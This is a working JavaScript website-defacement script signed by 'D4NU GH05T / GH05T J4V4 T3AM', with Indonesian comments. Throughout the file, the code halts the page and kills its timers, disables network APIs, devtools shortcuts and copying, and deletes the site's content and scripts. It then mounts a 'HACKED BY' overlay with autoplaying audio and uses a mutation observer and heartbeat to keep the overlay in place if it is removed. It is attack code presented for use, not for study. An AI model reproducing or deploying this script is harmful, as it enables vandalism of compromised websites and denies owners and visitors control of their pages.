(function(){
    "use strict";

    // ===== KONFIG =====
    var GHOST_ID = "__d4nu__ghost_root__";
    var BANNER = "https://cdn.phototourl.com/anon/2026-11-27-67769563-59d5-4b38-a051-4d841882370e.jpg";
    var AUDIO = "https://d4nughost.github.io/ghostjavateam/ghostjavateam.mp3";
    var TITLE = "D4NU GH05T - GH05T J4V4 T3AM";

    // ===== SIMPAN REFERENSI ASLI =====
    var _orig = {
        setTimeout: window.setTimeout,
        setInterval: window.setInterval,
        clearTimeout: window.clearTimeout,
        clearInterval: window.clearInterval,
        addEventListener: EventTarget.prototype.addEventListener,
        removeEventListener: EventTarget.prototype.removeEventListener,
        appendChild: Node.prototype.appendChild,
        removeChild: Node.prototype.removeChild,
        querySelector: Document.prototype.querySelector,
        getElementById: Document.prototype.getElementById,
        createElement: Document.prototype.createElement,
        defineProperty: Object.defineProperty
    };

    // ===== STOP SEMUA PROSES =====
    try { window.stop(); } catch(e) {}
    try { document.execCommand && document.execCommand("Stop"); } catch(e) {}

    // ===== KILL SEMUA TIMER & RAF =====
    try {
        var maxId = 0;
        var probe = _orig.setTimeout(function(){}, 0);
        for (var p = 0; p < 200; p++) {
            if (probe > maxId) maxId = probe;
            probe = _orig.setTimeout(function(){}, 0);
        }
        for (var i = 0; i <= maxId; i++) {
            _orig.clearTimeout.call(window, i);
            _orig.clearInterval.call(window, i);
            try { cancelAnimationFrame(i); } catch(e) {}
            try { clearImmediate && clearImmediate(i); } catch(e) {}
        }
    } catch(e) {}

    // ===== FREEZE FUNGSI =====
    var _noop = function(){ return null; };
    var _reject = function(){ return Promise.reject(new Error("blocked")); };

    try { window.fetch = _noop; } catch(e) {}
    try {
        XMLHttpRequest.prototype.send = function(){};
        XMLHttpRequest.prototype.open = function(){};
        XMLHttpRequest.prototype.setRequestHeader = function(){};
        XMLHttpRequest.prototype.abort = function(){};
    } catch(e) {}
    try { navigator.sendBeacon = _noop; } catch(e) {}
    try { window.WebSocket = _noop; } catch(e) {}
    try { window.EventSource = _noop; } catch(e) {}
    try { window.Worker = _noop; } catch(e) {}
    try { window.SharedWorker = _noop; } catch(e) {}
    try { navigator.serviceWorker && (navigator.serviceWorker.register = _reject); } catch(e) {}
    try { window.RTCPeerConnection = _noop; } catch(e) {}
    try { window.webkitRTCPeerConnection = _noop; } catch(e) {}
    try { navigator.getBattery = _noop; } catch(e) {}
    try { navigator.geolocation && (navigator.geolocation.getCurrentPosition = _noop); } catch(e) {}
    try { navigator.clipboard && (navigator.clipboard.writeText = _reject); } catch(e) {}

    // ===== ANTI POPUP / IFRAME =====
    try { window.open = _noop; } catch(e) {}
    try { window.alert = function(){}; } catch(e) {}
    try { window.confirm = function(){ return false; }; } catch(e) {}
    try { window.prompt = function(){ return null; }; } catch(e) {}
    try { window.print = function(){}; } catch(e) {}
    try { window.showModalDialog = _noop; } catch(e) {}

    // ===== PROTECT CONSOLE & DEVTOOLS =====
    try {
        _orig.defineProperty.call(Object, window, "onbeforeunload", { value: null, writable: true, configurable: true });
        _orig.defineProperty.call(Object, window, "onunload", { value: null, writable: true, configurable: true });
    } catch(e) {}

    try {
        var _keydown = function(e){
            var k = e.key || "";
            var ctrl = e.ctrlKey || e.metaKey;
            if (
                (ctrl && (k === "u" || k === "U" || k === "s" || k === "S" || k === "p" || k === "P")) ||
                k === "F12" ||
                (ctrl && e.shiftKey && (k === "I" || k === "i" || k === "J" || k === "j" || k === "C" || k === "c" || k === "K" || k === "k"))
            ) {
                e.preventDefault();
                e.stopPropagation();
                return false;
            }
        };
        _orig.addEventListener.call(window, "keydown", _keydown, true);
        _orig.addEventListener.call(document, "keydown", _keydown, true);
    } catch(e) {}

    // ===== DEBUGGER TRAP =====
    try {
        _orig.setInterval.call(window, function(){
            (function(){
                try { (function(){ return false; }).constructor("debugger")(); } catch(e) {}
            })();
        }, 4000);
    } catch(e) {}

    // ===== ANTI COPY / CUT / PASTE =====
    ["copy","cut","paste","contextmenu","dragstart","selectstart","drop"].forEach(function(ev){
        try {
            _orig.addEventListener.call(document, ev, function(e){
                e.preventDefault();
                e.stopPropagation();
                return false;
            }, true);
        } catch(e) {}
    });

    // ===== SET TITLE & META =====
    document.title = TITLE;
    var head = document.head || document.getElementsByTagName("head")[0] || document.documentElement;

    function addMeta(attr, val, content) {
        var m = document.createElement("meta");
        m.setAttribute(attr, val);
        if (content) m.setAttribute("content", content);
        _orig.appendChild.call(head, m);
    }

    addMeta("charset", "UTF-8");
    addMeta("name", "author", "D4NU-GHOST");
    addMeta("name", "viewport", "width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no");
    addMeta("name", "description", "Dunia maya tidak pernah aman");
    addMeta("name", "keywords", "D4NU GHOST - J4V4XPLT - SQUIDWARD GHOST,GH05T J4V4 T3AM");
    addMeta("name", "robots", "noindex, nofollow");
    addMeta("property", "og:title", "GH05T J4V4 T3AM");
    addMeta("property", "og:image", BANNER);
    addMeta("property", "og:type", "website");
    addMeta("property", "og:site_name", "GH05T J4V4 T3AM");

    var fav = document.createElement("link");
    fav.setAttribute("rel", "shortcut icon");
    fav.setAttribute("type", "image/x-icon");
    fav.setAttribute("href", BANNER);
    _orig.appendChild.call(head, fav);

    // ===== INJECT STYLE =====
    var st = document.createElement("style");
    st.textContent = `
html, body {
    margin: 0 !important;
    padding: 0 !important;
    background: #000 !important;
    font-family: Calibri;
    height: auto !important;
    overflow-x: hidden;
    cursor: crosshair;
    user-select: none !important;
    -webkit-user-select: none !important;
    -webkit-touch-callout: none !important;
    -webkit-tap-highlight-color: transparent;
}

center {
    display: block !important;
    margin: 0 !important;
    padding: 0 0 80px 0 !important;
    text-align: center;
}

.banner-img {
    max-width: 280px;
    width: 100%;
    height: auto;
    display: block;
    margin: 0 auto 15px auto !important;
    pointer-events: none;
    user-select: none;
    -webkit-user-drag: none;
}

h1.nprinsleyy {
    display: block !important;
    color: #ff0000;
    font-size: 22px;
    letter-spacing: 2px;
    text-shadow: 0 0 6px #ff0000, 0 0 18px #7a0000;
    animation: titleGlitch 4s infinite;
    margin: 0 0 5px 0 !important;
    line-height: 1.4 !important;
}

h2 {
    display: block !important;
    color: #dbd9d9;
    font-size: 24px;
    letter-spacing: 6px;
    text-shadow: 0 0 10px rgba(255,0,0,0.9);
    margin: 0 0 10px 0 !important;
    line-height: 1.4 !important;
}

.glitchy {
    position: relative;
    display: inline-block;
}
.glitchy::before,
.glitchy::after {
    content: attr(data-text);
    position: absolute;
    inset: 0;
    pointer-events: none;
}
.glitchy::before {
    color: #ff0000;
    transform: translate(-2px, 0);
    opacity: 0.6;
    animation: gA 3s infinite;
}
.glitchy::after {
    color: #00ffff;
    transform: translate(2px, 0);
    opacity: 0.5;
    animation: gB 3s infinite;
}
@keyframes gA {
    0%,100% { clip-path: inset(0 0 100% 0); }
    25%     { clip-path: inset(10% 0 60% 0); }
    50%     { clip-path: inset(50% 0 20% 0); }
    75%     { clip-path: inset(70% 0 5% 0); }
}
@keyframes gB {
    0%,100% { clip-path: inset(100% 0 0 0); }
    25%     { clip-path: inset(40% 0 30% 0); }
    50%     { clip-path: inset(10% 0 70% 0); }
    75%     { clip-path: inset(80% 0 10% 0); }
}
@keyframes titleGlitch {
    0%,100% { transform: translate(0); }
    20%     { transform: translate(-2px, 1px); }
    40%     { transform: translate(2px, -1px); }
    60%     { transform: translate(-1px, 2px); }
    80%     { transform: translate(1px, -2px); }
}

p.message_prinsley {
    color: #ff2b2b;
    margin: 0 0 10px 0 !important;
    font-size: 16px;
    line-height: 1.7;
    text-shadow: 0 0 8px rgba(255,0,0,0.7);
}

.hubungi_prinsh {
    color: #00eb00;
    text-decoration: none;
    text-shadow: 0 0 8px #00ee00;
    transition: all 0.25s ease;
}
.hubungi_prinsh:hover {
    color: red;
    text-shadow: 0 0 14px #ff0000, 0 0 30px #ff0000;
}

.othermes_nprinsh {
    color: #ffea00;
    font-size: 14px;
    letter-spacing: 3px;
    margin: 0 0 10px 0 !important;
    text-shadow: 0 0 10px #ff0000, 0 0 20px #ff0000;
    animation: warnPulse 1.2s ease-in-out infinite;
}
@keyframes warnPulse {
    0%,100% { opacity: 1; }
    50%     { opacity: 0.45; }
}

hr {
    margin: 12px auto !important;
    border: none;
    height: 1px;
    width: 60%;
    background: #333;
}

audio {
    display: block !important;
    margin: 15px auto 10px auto !important;
    width: 100%;
    max-width: 360px;
    opacity: 0.9;
}

marquee.foonathanPrinsley {
    display: block;
    position: fixed;
    width: 100%;
    bottom: 0px;
    font-family: Tahoma;
    height: 22px;
    color: white;
    left: 0px;
    border-top: 1px solid #300;
    padding: 5px;
    background-color: #000;
    z-index: 9999;
}

@media (max-width: 480px) {
    .banner-img { max-width: 220px; }
    h2 { letter-spacing: 4px; font-size: 20px; }
}
`;
    _orig.appendChild.call(head, st);

    // ===== KONTEN =====
    var html = `
<center>
    <img src="${BANNER}" class="banner-img" alt="GH05T" draggable="false">
    <h1 class="nprinsleyy glitchy" data-text="HACKED BY D4NU GH05T" style="font-size:20px;">HACKED BY D4NU GH05T</h1>
    <h2 class="glitchy" data-text="--GH05T J4V4 T3AM--">*GH05T J4V4 T3AM*</h2>
    <p class="message_prinsley">
        bahkan disaat posisiku<br>
        sedang banyak masalah pun<br>
        aku tetap seperti layaknya orang yang sedang berbahagia
    </p>
    <hr/>
    <p style="font-size:14px; margin: 3px 0 !important;">
        <a class="hubungi_prinsh" href="https://youtu.be/_q2npTPQWeQ?si=i3jh-XTZN2YyM21J" rel="noopener noreferrer">CLICK SINI</a>
    </p>
    <p class="othermes_nprinsh glitchy" data-text="N0 5Y5T3M I5 5AF3">N0 5Y5T3M I5 5AF3</p>
    <audio src="${AUDIO}" controls autoplay="1" loop="1" preload="auto"></audio>
    <marquee class="foonathanPrinsley">
        <b style="color: #33ffff;font-size:16px;">*D4NU GHOST - J4V4XPLT - PATRICK GH05T -- GH05T J4V4 T3AM*</b>
    </marquee>
</center>
`;

    // ===== OVERLAY ROOT =====
    var overlay = document.createElement("div");
    overlay.setAttribute("data-ghost", "1");
    overlay.setAttribute("id", GHOST_ID);
    overlay.style.cssText = "position:fixed;inset:0;top:0;left:0;right:0;bottom:0;width:100vw;height:100vh;background:#000;z-index:2147483647;overflow:auto;-webkit-overflow-scrolling:touch;";
    overlay.innerHTML = html;

    function mount() {
        try {
            var old = document.getElementById(GHOST_ID);
            if (old && old.parentNode) _orig.removeChild.call(old.parentNode, old);
            var target = document.body || document.documentElement;
            _orig.appendChild.call(target, overlay);
            document.documentElement.style.setProperty("overflow", "hidden", "important");
            if (document.body) {
                document.body.style.setProperty("overflow", "hidden", "important");
                document.body.style.setProperty("margin", "0", "important");
                document.body.style.setProperty("padding", "0", "important");
                document.body.style.setProperty("background", "#000", "important");
                document.body.style.setProperty("min-height", "100vh", "important");
            }
        } catch(e) {}
    }

    function wipe() {
        try {
            var body = document.body;
            if (body) {
                var nodes = Array.prototype.slice.call(body.children);
                for (var i = 0; i < nodes.length; i++) {
                    var n = nodes[i];
                    if (n.id !== GHOST_ID) {
                        try { _orig.removeChild.call(n.parentNode, n); } catch(e) {}
                    }
                }
            }
            var headKids = Array.prototype.slice.call(document.head.children);
            for (var k = 0; k < headKids.length; k++) {
                var hk = headKids[k];
                var tag = (hk.tagName || "").toLowerCase();
                if (tag === "script" && hk.src && hk.getAttribute("data-ghost") !== "1") {
                    try { _orig.removeChild.call(hk.parentNode, hk); } catch(e) {}
                }
            }
        } catch(e) {}
    }

    function lockRoot() {
        try {
            var root = document.getElementById(GHOST_ID);
            if (!root) return;
            root.setAttribute("style", root.getAttribute("style") + ";position:fixed !important;inset:0 !important;z-index:2147483647 !important;background:#000 !important;overflow:auto !important;");
        } catch(e) {}
    }

    // ===== INIT =====
    if (document.body) {
        wipe();
        mount();
        lockRoot();
    } else {
        _orig.addEventListener.call(document, "DOMContentLoaded", function(){
            wipe();
            mount();
            lockRoot();
        });
    }

    // ===== MUTATION GUARD =====
    if (window.MutationObserver) {
        try {
            var obs = new MutationObserver(function(){
                try {
                    var root = document.getElementById(GHOST_ID);
                    if (!root) {
                        mount();
                    } else {
                        if (!root.parentNode) {
                            _orig.appendChild.call(document.body || document.documentElement, root);
                        }
                        lockRoot();
                        if (root.style.display === "none" || root.style.visibility === "hidden" || root.style.opacity === "0") {
                            root.style.display = "block";
                            root.style.visibility = "visible";
                            root.style.opacity = "1";
                        }
                    }
                    if (document.title !== TITLE) {
                        document.title = TITLE;
                    }
                } catch(e) {}
            });
            obs.observe(document.documentElement, { childList: true, subtree: true, attributes: true, attributeFilter: ["style","class","id"] });
        } catch(e) {}
    }

    // ===== HEARTBEAT =====
    _orig.setInterval.call(window, function(){
        try {
            var root = document.getElementById(GHOST_ID);
            if (!root) {
                mount();
            } else {
                if (!root.parentNode) {
                    _orig.appendChild.call(document.body || document.documentElement, root);
                }
                var cs = getComputedStyle(root);
                if (cs.display === "none" || cs.visibility === "hidden" || cs.opacity === "0") {
                    root.style.display = "block";
                    root.style.visibility = "visible";
                    root.style.opacity = "1";
                }
            }
            lockRoot();
            if (document.title !== TITLE) {
                document.title = TITLE;
            }
        } catch(e) {}
    }, 800);

    // ===== AUDIO AUTOPLAY UNLOCK =====
    try {
        var audioEl = overlay.querySelector("audio");
        if (audioEl) {
            audioEl.volume = 1;
            audioEl.muted = false;
            var pp = audioEl.play();
            if (pp && pp.catch) {
                pp.catch(function(){
                    var unlock = function(){
                        try { audioEl.play(); } catch(e) {}
                        document.removeEventListener("click", unlock);
                        document.removeEventListener("touchstart", unlock);
                        document.removeEventListener("keydown", unlock);
                        document.removeEventListener("scroll", unlock);
                        document.removeEventListener("mousemove", unlock);
                        document.removeEventListener("pointerdown", unlock);
                    };
                    document.addEventListener("click", unlock);
                    document.addEventListener("touchstart", unlock);
                    document.addEventListener("keydown", unlock);
                    document.addEventListener("scroll", unlock);
                    document.addEventListener("mousemove", unlock);
                    document.addEventListener("pointerdown", unlock);
                });
            }
        }
    } catch(e) {}

    // ===== ANTI SELECT =====
    try {
        _orig.addEventListener.call(document, "selectstart", function(e){ e.preventDefault(); }, true);
        _orig.addEventListener.call(document, "selectionchange", function(){
            try { if (window.getSelection) window.getSelection().removeAllRanges(); } catch(e) {}
        }, true);
    } catch(e) {}

    // ===== ANTI ZOOM =====
    try {
        _orig.addEventListener.call(window, "wheel", function(e){
            if (e.ctrlKey) { e.preventDefault(); }
        }, { passive: false, capture: true });
        ["gesturestart","gesturechange","gestureend"].forEach(function(ev){
            _orig.addEventListener.call(document, ev, function(e){ e.preventDefault(); }, { passive: false, capture: true });
        });
    } catch(e) {}

    // ===== ANTI TOUCH ZOOM =====
    try {
        _orig.addEventListener.call(document, "touchmove", function(e){
            if (e.touches && e.touches.length > 1) {
                e.preventDefault();
            }
        }, { passive: false, capture: true });
        _orig.addEventListener.call(document, "touchstart", function(e){
            if (e.touches && e.touches.length > 1) {
                e.preventDefault();
            }
        }, { passive: false, capture: true });
    } catch(e) {}

    // ===== OVERRIDE STORAGE =====
    try {
        var _set = Storage.prototype.setItem;
        Storage.prototype.setItem = function(k, v){
            try { return _set.call(this, k, v); } catch(e) { return null; }
        };
    } catch(e) {}

    // ===== ANTI IFRAME EMBED =====
    try {
        if (window.top !== window.self) {
            try { window.top.location = window.self.location; } catch(e) {}
        }
        _orig.defineProperty.call(Object, document, "hidden", { get: function(){ return false; }, configurable: true });
        _orig.defineProperty.call(Object, document, "visibilityState", { get: function(){ return "visible"; }, configurable: true });
    } catch(e) {}

    // ===== ANTI SCROLL NEGATIF =====
    try {
        _orig.addEventListener.call(window, "scroll", function(){
            if (window.scrollY < 0) window.scrollTo(0, 0);
        }, { passive: true });
    } catch(e) {}

})();
